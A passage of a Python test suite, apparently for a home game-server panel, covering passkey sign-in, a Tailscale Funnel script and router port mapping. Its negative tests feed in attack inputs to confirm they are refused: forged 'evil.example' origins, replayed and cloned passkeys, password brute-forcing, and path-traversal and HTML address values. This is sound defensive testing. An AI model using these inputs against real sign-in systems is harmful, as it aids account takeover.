    PUBLIC = "panel.example.net"
    AT_HOME, AWAY = {"Host": DoorTest.NAME}, {"Host": PUBLIC, "Cf-Access-Jwt-Assertion": "x"}

    def add(self, phone, at=None, password="correct horse", **more):
        at = at or self.AT_HOME
        status, asked = self.ask("/api/passkey", {"do": "new", "password": password}, at)
        if status != 200:
            return status, asked
        return self.ask("/api/passkey", {"do": "add", "name": "iphone", **phone.make(asked, **{"origin": "https://" + at["Host"], **more})}, at)

    def enter(self, phone, at=None, origin=None, **more):
        """Signs in with it, as somebody who isn't signed in."""
        at = {**(at or self.AT_HOME), "Cookie": ""}
        status, asked = self.ask("/api/passkey", {"do": "start"}, at)
        if status != 200:
            return status, asked
        return self.ask("/api/passkey", {"do": "finish", **phone.sign(asked, origin or "https://" + at["Host"], **more)}, at)

    def test_adding_one_and_signing_in_with_it(self):
        self.assertEqual(self.ask("/api/setup", headers=self.AT_HOME)[1], {"open": False, "passkey": False})
        self.assertEqual(self.enter(FakePhone())[0], 409)
        for kind in ("ec", "ed", "rsa"):
            phone = FakePhone(kind)
            status, now = self.add(phone)
            self.assertEqual((status, now["here"], now["others"], now["passkeys"][-1]["host"], now["passkeys"][-1]["name"]), (200, self.NAME, [self.PUBLIC], self.NAME, "iphone"), now)
            self.assertNotIn("key", now["passkeys"][-1])
            self.assertIsNone(now["passkeys"][-1]["used"])
            self.assertEqual(self.enter(phone), (200, {"ok": True}))
            self.assertIn("HttpOnly; SameSite=Strict; Secure", self.headers["Set-Cookie"])
            cookie = self.headers["Set-Cookie"].split(";")[0]
            self.assertEqual(self.ask("/api/state", headers={**self.AT_HOME, "Cookie": cookie})[1]["me"]["role"], "owner")
            used = self.ask("/api/passkey", {"do": "status"}, self.AT_HOME)[1]["passkeys"][-1]["used"]  # so you can see it worked
            self.assertLess(abs(used - time.time() * 1000), 60000)
        self.assertTrue(self.ask("/api/setup", headers=self.AT_HOME)[1]["passkey"])
        path = os.path.join(self.dir, "passkeys.json")
        self.assertEqual(os.stat(path).st_mode & 0o777, 0o600)
        self.stop()
        self.launch()
        self.assertEqual(self.enter(phone)[0], 200)
        self.assertEqual(self.ask("/api/login", {"password": "correct horse"}, {"Cookie": ""})[0], 200)  # the backup

    def test_it_belongs_to_one_address(self):
        phone, other = FakePhone(), FakePhone()
        self.assertEqual(self.add(phone)[0], 200)
        self.assertFalse(self.ask("/api/setup", headers=self.AWAY)[1]["passkey"])
        self.assertEqual(self.enter(phone, self.AWAY)[0], 409)
        self.assertEqual(self.add(other, self.AWAY)[0], 200)
        self.assertEqual((self.enter(phone)[0], self.enter(other, self.AWAY)[0]), (200, 200))
        self.assertEqual((self.enter(other)[0], self.enter(phone, self.AWAY)[0]), (403, 403))
        self.assertEqual(self.enter(phone, origin="https://" + self.PUBLIC)[0], 403)
        self.assertEqual(self.enter(phone, origin=self.ORIGIN)[0], 403)  # the friends' door has the same name, but isn't the same page
        self.assertEqual(self.enter(phone, host=self.PUBLIC)[0], 403)
        numbers = {"Host": f"127.0.0.1:{self.port}"}
        self.assertEqual(self.ask("/api/passkey", {"do": "status"}, numbers)[1]["here"], "")
        self.assertEqual(self.ask("/api/passkey", {"do": "new", "password": "correct horse"}, numbers)[0], 409)
        local = {"Host": f"localhost:{self.port}"}
        mine = FakePhone()
        self.assertEqual(self.add(mine, local, origin="http://" + local["Host"])[0], 200)
        self.assertEqual(self.enter(mine, local, origin="http://" + local["Host"])[0], 200)

    def test_what_must_not_work(self):
        phone = FakePhone()
        self.assertEqual(self.add(phone, password="wrong")[0], 403)
        for do in ("status", "new", "add", "remove", "", None):
            self.assertEqual(self.ask("/api/passkey", {"do": do, "password": "correct horse"}, {**self.AT_HOME, "Cookie": ""})[0], 401, do)
        self.assertEqual(self.ask("/api/passkey", {"do": "nope"}, self.AT_HOME)[0], 400)
        self.assertEqual(self.add(phone, origin="https://evil.example")[0], 403)
        self.assertEqual(self.add(phone, flags=0x41)[0], 403)  # nobody checked who it was
        self.assertEqual(self.add(FakePhone("p384"))[0], 403)
        self.assertEqual(self.add(phone)[0], 200)
        self.assertEqual(self.add(phone)[0], 409)
        _, asked = self.ask("/api/passkey", {"do": "start"}, self.AT_HOME)
        self.assertEqual(self.ask("/api/passkey", {"do": "add", **FakePhone().make(asked, "https://" + self.NAME)}, self.AT_HOME)[0], 403)  # a challenge for something else
        answer = {"do": "finish", **phone.sign(asked, "https://" + self.NAME)}
        self.assertEqual([self.ask("/api/passkey", answer, {**self.AT_HOME, "Cookie": ""})[0] for _ in range(2)], [200, 403])  # it works once
        self.assertEqual(self.enter(phone, flags=0x01)[0], 403)
        self.assertEqual(self.enter(phone, crossOrigin=True, topOrigin="https://evil.example")[0], 403)
        thief = FakePhone()
        thief.ident = phone.ident
        self.assertEqual(self.enter(thief)[0], 403)
        phone.count = 5
        self.assertEqual(self.enter(phone)[0], 200)
        status, answer = self.enter(phone)  # the same count again: there are two of them
        self.assertEqual(status, 403)
        self.assertIn("copied", answer["error"])
        for bad in ({}, {"id": 5}, {"id": passkey.text(phone.ident)}, {"id": passkey.text(phone.ident), "client": "%", "auth": [], "signature": 1}):
            self.assertEqual(self.ask("/api/passkey", {"do": "finish", **bad}, {**self.AT_HOME, "Cookie": ""})[0], 403, bad)
        for _ in range(4):
            self.add(phone, password="wrong")
        self.assertEqual(self.add(phone, password="wrong")[0], 403)
        self.assertEqual(self.add(FakePhone())[0], 429)

    def test_not_at_the_door_and_not_for_helpers(self):
        phone = FakePhone()
        self.assertEqual(self.add(phone)[0], 200)
        self.assertEqual(self.sign_with(phone)[0], 403)
        for do in ("new", "status", "add", "remove"):
            self.assertEqual(self.knock("/api/passkey", {"do": do, "password": "correct horse"}, cookie=self.cookie)[0], 400, do)
        self.assertNotIn("passkey", self.knock("/api/setup")[1])
        code, _ = self.link()
        friend = FakePhone()
        self.assertEqual(self.join_with(friend, code)[0], 200)
        token = self.got().split(";")[0].split("=", 1)[1]
        self.assertEqual(self.enter(friend)[0], 403)  # a friend's doesn't work at home
        for do in ("new", "status", "add", "remove"):
            self.assertEqual(self.ask("/api/passkey", {"do": do, "password": "correct horse"}, {**self.AT_HOME, "Cookie": "classypanel=" + token})[0], 403, do)

    def test_two_step_and_a_new_password(self):
        self.put("two-step.json", json.dumps({"owner": {"secret": "JBSWY3DPEHPK3PXP", "last": 0}}))
        phone = FakePhone()
        self.assertEqual(self.add(phone)[0], 200)
        self.assertEqual(self.enter(phone)[0], 200)  # the device checked who it is, so there's no code to type
        cookie = self.headers["Set-Cookie"].split(";")[0]
        self.assertEqual(self.ask("/api/password", {"old": "correct horse", "new": "battery staple"})[0], 200)
        self.assertEqual(self.ask("/api/state", headers={**self.AT_HOME, "Cookie": cookie})[0], 401)
        self.assertEqual(self.enter(phone)[0], 200)

    def test_removing_them(self):
        phone, other = FakePhone(), FakePhone()
        self.add(phone)
        _, now = self.add(other)
        remove = {"do": "remove", "id": now["passkeys"][0]["id"]}
        status, now = self.ask("/api/passkey", remove, self.AT_HOME)
        self.assertEqual((status, [k["id"] for k in now["passkeys"]]), (200, [passkey.text(other.ident)]))
        self.assertEqual(self.ask("/api/passkey", remove, self.AT_HOME)[0], 409)
        self.assertEqual((self.enter(phone)[0], self.enter(other)[0]), (403, 200))
        off = lambda: subprocess.run([sys.executable, "-I", os.path.join(ROOT, "app", "panel.py"), "passkeys-off"], capture_output=True, text=True,  # noqa: E731
                                     env={"PATH": "/usr/bin:/bin", "STATE_DIRECTORY": self.dir})
        self.assertIn("are removed", off().stdout)
        self.assertEqual(self.enter(other)[0], 409)
        self.assertEqual(self.ask("/api/passkey", {"do": "status"}, self.AT_HOME)[1]["passkeys"], [])
        os.remove(os.path.join(self.dir, "passkeys.json"))
        self.assertIn("no passkeys", off().stdout)

    def test_inside_another_ones_phone_app(self):
        phone, app = FakePhone(), "https://maple.example.net"
        inside = {**self.AT_HOME, "X-Classypanel-App": app}
        self.assertEqual(self.add(phone)[0], 200)
        framed = {"crossOrigin": True, "topOrigin": app}
        self.assertEqual(self.enter(phone, **framed)[0], 403)
        self.assertEqual(self.enter(phone, inside, **framed)[0], 200)
        self.assertIn("Partitioned", self.headers["Set-Cookie"])
        self.assertEqual(self.enter(phone, inside, crossOrigin=True, topOrigin="https://evil.example")[0], 403)


for name in [n for n in vars(DoorTest) if n.startswith("test_")]:
    setattr(OwnerPasskeyTest, name, None)  # those ran already


class DoorScriptTest(unittest.TestCase):
    """deploy/door.sh, with a stand-in for the tailscale command that keeps what it shares, like the real one."""
    setUp_again = TailscaleScriptTest.setUp

    def setUp(self):
        self.setUp_again()
        d = self.dir
        with open(f"{d}/tailscale", "w") as f:
            f.write(f"""#!/bin/bash
echo "tailscale $*" >> {d}/calls
if [ "$1" = status ]; then echo '{{"BackendState": "'$([ -e {d}/up ] && echo Running || echo Stopped)'", "Self": {{"DNSName": "'$(cat {d}/name)'."}}}}'; fi
if [ "$1 $2" = "serve status" ]; then cat {d}/shared 2>/dev/null || echo '{{}}'; fi
if [ "$1" = funnel ]; then
  if [ "${{@: -1}}" = off ]; then [ -e {d}/stuck ] && exit 1; rm -f {d}/shared; exit 0; fi
  if [ ! -e {d}/allowed ]; then
    printf '\\nFunnel is not enabled on your tailnet.\\nTo enable, visit:\\n\\n         https://login.tailscale.com/f/funnel?node=nABC\\n\\n'
    for _ in $(seq 100); do [ -e {d}/allowed ] && break; sleep 0.05; done
    [ -e {d}/allowed ] || exit 0
  fi
  echo '{{"TCP": {{"8443": {{"HTTPS": true}}}}, "Web": {{"homebase.tail1234.ts.net:8443": {{"Handlers": {{"/": {{"Proxy": "http://127.0.0.1:8091"}}}}}}}}, "AllowFunnel": {{"homebase.tail1234.ts.net:8443": true}}}}' > {d}/shared
fi
exit 0
""")
        open(f"{d}/up", "w").close()

    def start(self, *args, patience="20"):
        d = self.dir
        return subprocess.Popen(["bash", os.path.join(ROOT, "deploy", "door.sh"), *args], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True,
                                env={"PATH": "/usr/bin:/bin", "TAILSCALE_TEST": "1", "TAILSCALE": f"{d}/tailscale", "SYSTEMCTL": f"{d}/systemctl",
                                     "DOOR_ANSWERS": f"{d}/answer.json", "CLASSYPANEL_DOOR": f"{d}/door.json", "DOOR_PATIENCE": patience})

    def run_it(self, *args, **more):
        ran = self.start(*args, **more)
        out = ran.communicate(timeout=30)[0]
        return ran.returncode, out

    def state(self):
        try:
            with open(f"{self.dir}/door.json") as f:
                return json.load(f)
        except FileNotFoundError:
            return None

    def test_open_with_the_owners_yes_and_close(self):
        with open(f"{self.dir}/answer.json", "w") as f:
            json.dump({"do": "on"}, f)
        ran = self.start()
        for _ in range(200):
            if (self.state() or {}).get("state") == "waiting":
                break
            time.sleep(0.02)
        self.assertEqual(self.state(), {"state": "waiting", "link": "https://login.tailscale.com/f/funnel?node=nABC"})
        open(f"{self.dir}/allowed", "w").close()
        out = ran.communicate(timeout=30)[0]
        self.assertEqual(ran.returncode, 0, out)
        self.assertEqual(self.state(), {"state": "open", "host": "homebase.tail1234.ts.net:8443"})
        self.assertEqual(os.stat(f"{self.dir}/door.json").st_mode & 0o777, 0o644)
        self.assertFalse(os.path.exists(f"{self.dir}/answer.json"))
        with open(f"{self.dir}/calls") as f:
            calls = f.read()
        self.assertIn("systemctl enable -q --now classypanel-door.socket", calls)
        self.assertIn("tailscale funnel --bg --yes --https=8443 http://127.0.0.1:8091", calls)
        self.assertNotIn("--https=443", calls)
        self.assertNotIn("8090", calls)
        self.assertEqual(self.run_it("on")[0], 0)  # again is fine
        self.assertEqual(self.run_it("off")[0], 0)
        self.assertIsNone(self.state())
        self.assertFalse(os.path.exists(f"{self.dir}/shared"))
        with open(f"{self.dir}/calls") as f:
            self.assertIn("systemctl disable -q --now classypanel-door.socket", f.read())

    def test_when_it_doesnt_open_or_close(self):
        code, out = self.run_it("on", patience="0.3")  # nobody said yes
        self.assertEqual((code, self.state()["state"]), (1, "failed"), out)
        self.assertFalse(os.path.exists(f"{self.dir}/shared"))
        os.remove(f"{self.dir}/up")
        self.assertEqual(self.run_it("on")[0], 1)
        self.assertIn("isn't signed in", self.state()["error"])
        open(f"{self.dir}/up", "w").close()
        with open(f"{self.dir}/shared", "w") as f:  # something of the owner's own is there already
            json.dump({"TCP": {"8443": {"HTTPS": True}}, "Web": {"homebase.tail1234.ts.net:8443": {"Handlers": {"/": {"Proxy": "http://127.0.0.1:3000"}}}}}, f)
        self.assertEqual(self.run_it("on")[0], 1)
        self.assertIn("something else", self.state()["error"])
        self.assertTrue(os.path.exists(f"{self.dir}/shared"))  # and it stays
        self.assertEqual(self.run_it("off")[0], 0)
        self.assertTrue(os.path.exists(f"{self.dir}/shared"))  # also when the door is closed
        os.remove(f"{self.dir}/shared")
        open(f"{self.dir}/allowed", "w").close()
        self.assertEqual(self.run_it("on")[0], 0)
        open(f"{self.dir}/stuck", "w").close()
        code, out = self.run_it("off")
        self.assertEqual((code, self.state()["state"]), (1, "failed"), out)  # not "open", so the panel refuses everyone anyway
        for args in (("maybe",), ()):
            self.assertEqual(self.run_it(*args)[0], 1)


for _test in (BuildTest, TimesTest, MemoryTest, CopiesTest, HelpersTest, TwoStepTest, PanelUpdateTest, PairTest):
    for _name in ("setUp", "launch", "stop", "put", "calls", "ask", "sign_in"):
        setattr(_test, _name, getattr(PanelTest, _name))
for _test in (DoorTest,):  # with a set-up of its own
    for _name in ("launch", "stop", "put", "calls", "ask", "sign_in"):
        setattr(_test, _name, getattr(PanelTest, _name))


class FakeRouter:
    """A router that lets programs open ports (UPnP), or NAT-PMP, or neither. It keeps its lines in self.lines."""

    def __init__(self, test, upnp=True, pmp=False):
        self.lines, self.asked, self.outside, self.lease_ok, self.elsewhere = {}, [], "1.2.3.4", True, None
        router = self

        class Web(http.server.BaseHTTPRequestHandler):
            def log_message(self, *args):
                pass

            def say(self, status, text):
                self.send_response(status)
                self.send_header("Content-Length", str(len(text)))
                self.end_headers()
                self.wfile.write(text.encode())

            def do_GET(self):
                self.say(200, '<?xml version="1.0"?><root xmlns="urn:schemas-upnp-org:device-1-0"><device><friendlyName>Home Router</friendlyName><serviceList><service>'
                              '<serviceType>urn:schemas-upnp-org:service:WANIPConnection:1</serviceType>'
                              f'<controlURL>{router.elsewhere or "/control"}</controlURL></service></serviceList></device></root>')

            def do_POST(self):
                body = self.rfile.read(int(self.headers["Content-Length"])).decode()
                what = self.headers["SOAPAction"].strip('"').split("#")[1]
                said = dict(re.findall(r"<(New\w+)>([^<]*)</", body))
                router.asked.append(what)
                key, answer, wrong = (said.get("NewExternalPort"), said.get("NewProtocol")), {}, None
                if what == "GetExternalIPAddress":
                    answer = {"NewExternalIPAddress": router.outside}
                elif what == "GetSpecificPortMappingEntry":
                    if key in router.lines:
                        answer = {"NewInternalClient": router.lines[key][0], "NewPortMappingDescription": router.lines[key][1]}
                    else:
                        wrong = 714
                elif what == "AddPortMapping":
                    if said["NewLeaseDuration"] != "0" and not router.lease_ok:
                        wrong = 725
                    else:
                        router.lines[key] = said["NewInternalClient"], said["NewPortMappingDescription"], int(said["NewLeaseDuration"])
                elif what == "DeletePortMapping":
                    del router.lines[key]
                if wrong:
                    return self.say(500, f"<e><errorCode>{wrong}</errorCode><errorDescription>No</errorDescription></e>")
                self.say(200, "<e>" + "".join(f"<{k}>{v}</{k}>" for k, v in answer.items()) + "</e>")

        web = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Web)
        threading.Thread(target=web.serve_forever, args=(0.05,), daemon=True).start()
        test.addCleanup(web.server_close)
        test.addCleanup(web.shutdown)

        def udp(answer):
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.bind(("127.0.0.1", 0))

            def listen():
                with contextlib.suppress(OSError):
                    while True:
                        data, sender = sock.recvfrom(2048)
                        if not data:
                            return
                        if said := answer(data):
                            sock.sendto(said, sender)

            def close():  # a word to itself, because closing it doesn't wake the thread
                with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as last:
                    last.sendto(b"", sock.getsockname())
                thread.join()
                sock.close()
            thread = threading.Thread(target=listen, daemon=True)
            thread.start()
            test.addCleanup(close)
            return str(sock.getsockname()[1])

        def natpmp(data):
            if not pmp:
                return None
            if data == b"\0\0":
                return struct.pack("!BBHI4s", 0, 128, 0, 1, socket.inet_aton(self.outside))
            _, kind, _, inside, port, hold = struct.unpack("!BBHHHI", data)
            key = str(inside), "TCP" if kind == 2 else "UDP"
            if hold:
                self.lines[key] = "127.0.0.1", "", hold
            else:
                self.lines.pop(key, None)
            return struct.pack("!BBHIHHI", 0, 128 + kind, 0, 1, inside, port, hold)
        self.env = {"SSDP_PORT": udp(lambda data: f"HTTP/1.1 200 OK\r\nLOCATION: http://127.0.0.1:{web.server_port}/root.xml\r\n\r\n".encode() if upnp else None),
                    "PMP_PORT": udp(natpmp), "ROUTES_FILE": os.path.join(test.dir, "routes")}
        with open(self.env["ROUTES_FILE"], "w") as f:
            f.write("Iface Destination Gateway Flags RefCnt Use Metric Mask MTU Window IRTT\neth0 00000000 0100007F 0003 0 0 100 00000000 0 0 0\n")


class FromAnywhereTest(unittest.TestCase):
    """Friends outside this home: the real router.py and updates.py, with a made-up router and a made-up internet."""
    kinds, more_env = {}, {}

    def setUp(self):
        self.answers = True
        test = self

        class Internet(http.server.BaseHTTPRequestHandler):
            def log_message(self, *args):
                pass

            def do_GET(self):
                test.seen.append(self.path)
                text = json.dumps({"ip": "1.2.3.9"} if self.path.startswith("/?") else {"online": test.answers, "expires_at": int(time.time() * 1000) + 45_000}).encode()
                self.send_response(200)
                self.send_header("Content-Length", str(len(text)))
                self.end_headers()
                self.wfile.write(text)
        self.seen = []
        web = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Internet)
        threading.Thread(target=web.serve_forever, args=(0.05,), daemon=True).start()
        self.addCleanup(web.server_close)
        self.addCleanup(web.shutdown)
        PanelTest.setUp(self)
        self.put("active", "active")
        self.net = f"http://127.0.0.1:{web.server_port}"
        self.helper_on("updates", UPDATES_SOCKET=os.path.join(self.dir, "updates.sock"), MY_ADDRESS=self.net, KNOCK_API=self.net)
        self.router = FakeRouter(self, **self.kinds)
        self.router_on()
        self.door = str(self.game.status)
        self.sign_in()

    def helper_on(self, name, **env):
        helper = subprocess.Popen([sys.executable, "-I", f"{ROOT}/app/{name}.py"], text=True, stdout=subprocess.PIPE, env=env)
        self.addCleanup(helper.communicate)
        self.addCleanup(helper.terminate)
        self.assertEqual(helper.stdout.readline(), "ready\n")
        return helper

    def router_on(self, **env):
        return self.helper_on("router", ROUTER_SOCKET=self.more_env["CLASSYPANEL_ROUTER"], CREDENTIALS_DIRECTORY=self.dir, **self.router.env, **env)

    def settings(self, config):
        self.more_env = {"CLASSYPANEL_ROUTER": os.path.join(self.dir, "router.sock")}
        config.update(watch_seconds=0.05, router_seconds=0.2)
        config["servers"][0]["updates_socket"] = os.path.join(self.dir, "updates.sock")
        self.put("servers.json", json.dumps(config))

    def far(self, do, **more):
        return self.ask("/api/minecraft/far", {"do": do, **more})

    def join_says(self):
        with open(os.path.join(self.dir, "far.json")) as f:
            return panel.Panel.far_address(type("P", (), {"far": json.load(f)}), {"id": "minecraft"})


for _name in ("launch", "stop", "put", "calls", "ask", "sign_in"):
    setattr(FromAnywhereTest, _name, vars(PanelTest)[_name])


class RouterSwitchTest(FromAnywhereTest):
    def test_on_and_off(self):
        status, found = self.far("look")
        self.assertEqual((status, found["router"]["can"], found["router"]["open"], found["on"], found["router"]["name"]), (200, True, False, False, "Home Router"), found)
        self.assertEqual(self.router.lines, {})
        status, found = self.far("on")
        self.assertEqual((status, found["on"], found["outside"]), (200, True, "1.2.3.4"), found)
        self.assertEqual(self.router.lines, {(self.door, "TCP"): ("127.0.0.1", f"classypanel {self.door}", 7200)})
        self.assertEqual(self.join_says(), {"outside": "1.2.3.4"})
        status, found = self.far("off")
        self.assertEqual((status, found["on"], self.router.lines, self.join_says()), (200, False, {}, {}))

    def test_the_line_is_asked_for_again(self):
        self.far("on")
        self.router.lines.clear()  # it ran out, or the router was restarted
        self.wait_for(lambda: self.router.lines)
        self.router.lines[(self.door, "TCP")] = "127.0.0.2", "someone's console", 0
        self.wait_for(lambda: "already sends port" in (self.far("look")[1].get("trouble") or ""))
        self.assertEqual(self.router.lines[(self.door, "TCP")][0], "127.0.0.2")

    def wait_for(self, true):
        end = time.monotonic() + 15
        while not true():
            self.assertLess(time.monotonic(), end, "it didn't happen")
            time.sleep(0.05)

    def test_someone_elses_line_stays(self):
        self.router.lines[(self.door, "TCP")] = "127.0.0.2", "someone's console", 0
        status, found = self.far("on")
        self.assertEqual(status, 409, found)
        self.assertIn("127.0.0.2", found["error"])
        self.far("off")
        self.assertEqual(self.router.lines[(self.door, "TCP")][1], "someone's console")

    def test_a_line_made_by_hand_stays(self):
        self.router.lines[(self.door, "TCP")] = "127.0.0.1", "my server", 0
        self.assertTrue(self.far("look")[1]["router"]["open"])
        self.far("on")
        self.far("off")
        self.assertEqual(self.router.lines[(self.door, "TCP")][1], "my server")

    def test_a_router_that_only_knows_lines_that_stay(self):
        self.router.lease_ok = False
        self.assertEqual(self.far("on")[0], 200)
        self.assertEqual(self.router.lines[(self.door, "TCP")][2], 0)

    def test_a_provider_that_shares_addresses(self):
        for address in ("100.70.1.2", "192.168.1.20"):
            self.router.outside = address
            found = self.far("look")[1]
            self.assertEqual((found["router"]["shared"], found["outside"]), (True, None))

    def test_a_router_that_points_somewhere_else(self):
        self.router.elsewhere = "http://203.0.113.50/control"
        self.assertEqual(self.far("on")[0], 502)
        self.assertEqual(self.router.asked, [])

    def test_check_from_outside(self):
        status, found = self.far("check")
        self.assertEqual((status, found["answers"], found["outside"]), (200, True, "1.2.3.9"), found)
        self.assertEqual(self.seen[-1], f"/status/java/1.2.3.9:{self.door}")
        self.assertEqual(self.join_says(), {"outside": "1.2.3.9"})
        self.answers = False
        found = self.far("check")[1]
        self.assertEqual((found["answers"], found["works"], self.join_says()), (False, None, {}))
        self.assertTrue(found["failed"] and 40 <= found["again"] <= 46, found)  # the same answer comes back until then
        found = self.far("worked")[1]  # a friend got in
        self.assertEqual((found["by"], found["failed"], self.join_says()), ("friend", None, {"outside": "1.2.3.9"}))
        self.assertTrue(self.far("worked", on=False)[1]["failed"])
        self.assertEqual(self.join_says(), {})
        self.put("active", "inactive")
        self.assertEqual(self.far("check")[0], 409)

    def test_a_friend_cant_get_in_without_an_address(self):
        self.assertEqual(self.far("worked")[0], 409)

    def test_an_address_of_your_own(self):
        for bad in ("a b.net", "x", "play.example.net/../x", "<b>.net", "-a.net"):
            self.assertEqual(self.far("address", address=bad)[0], 400, bad)
        self.assertEqual(self.far("address", address=f" https://Play.Example.net:{self.door}/ ")[1]["address"], "play.example.net")
        self.assertEqual(self.join_says(), {"outside": "play.example.net"})
        self.far("check")
        self.assertEqual(self.seen, [f"/status/java/play.example.net:{self.door}"])  # nobody has to be asked for this home's address
        self.assertIsNone(self.far("address", address="")[1]["address"])
        self.assertEqual(self.far("outside")[1]["outside"], "1.2.3.9")  # what its record has to say
        self.assertEqual(self.join_says(), {})  # looking it up doesn't make it work

    def test_who_will_play_is_asked_once(self):
        friends = lambda: self.ask("/api/state?server=minecraft")[1]["friends"]
        self.assertEqual(friends(), "ask")
        self.assertTrue(self.far("home", on=True)[1]["home"])
        self.assertEqual(friends(), "home")
        self.far("home", on=False)
        self.assertEqual(friends(), "no")
        self.far("home", on=True)
        self.assertFalse(self.far("on")[1]["home"])
        self.assertEqual(friends(), "yes")
        self.far("off")
        self.assertEqual(friends(), "no")

    def test_some_ports_never_open(self):
        for port in (self.game.rcon, self.port, 22):
            with self.assertRaises(panel.Problem):
                panel.ask_helper(self.more_env["CLASSYPANEL_ROUTER"], {"op": "open", "ports": [[port, "TCP"]]})
        self.assertEqual(self.router.lines, {})

    def test_uninstalling_takes_the_line_away(self):
        self.far("on")
        self.process.terminate()  # uninstall.sh does this first, or the panel would ask for it again
        self.process.wait()
        subprocess.run([sys.executable, "-I", f"{ROOT}/app/router.py", "--forget", os.path.join(self.dir, "far.json")], env=self.router.env, check=True)
        self.assertEqual(self.router.lines, {})

    def test_it_stops_when_there_is_nothing_to_do(self):
        os.remove(self.more_env["CLASSYPANEL_ROUTER"])
        self.assertEqual(self.router_on(ROUTER_IDLE="0.1").wait(5), 0)

    def test_only_the_owner(self):
        self.assertEqual(self.ask("/api/minecraft/far", {"do": "nonsense"})[0], 400)
        self.cookie = ""
        self.assertEqual(self.far("look")[0], 401)


class PlainRouterTest(FromAnywhereTest):
    kinds = {"upnp": False}

    def test_the_steps_are_what_is_left(self):
        found = self.far("look")[1]
        self.assertEqual((found["router"]["can"], found["router"]["router"], found["router"]["me"]), (False, "127.0.0.1", "127.0.0.1"))
        self.assertEqual(self.far("on")[0], 409)


class PmpRouterTest(FromAnywhereTest):
    kinds = {"upnp": False, "pmp": True}

    def test_on_and_off(self):
        found = self.far("on")[1]
        self.assertEqual((found["on"], found["outside"]), (True, "1.2.3.4"), found)
        self.assertEqual(self.router.lines, {(self.door, "TCP"): ("127.0.0.1", "", 7200)})
        self.far("off")
        self.assertEqual(self.router.lines, {})


if __name__ == "__main__":
    unittest.main()
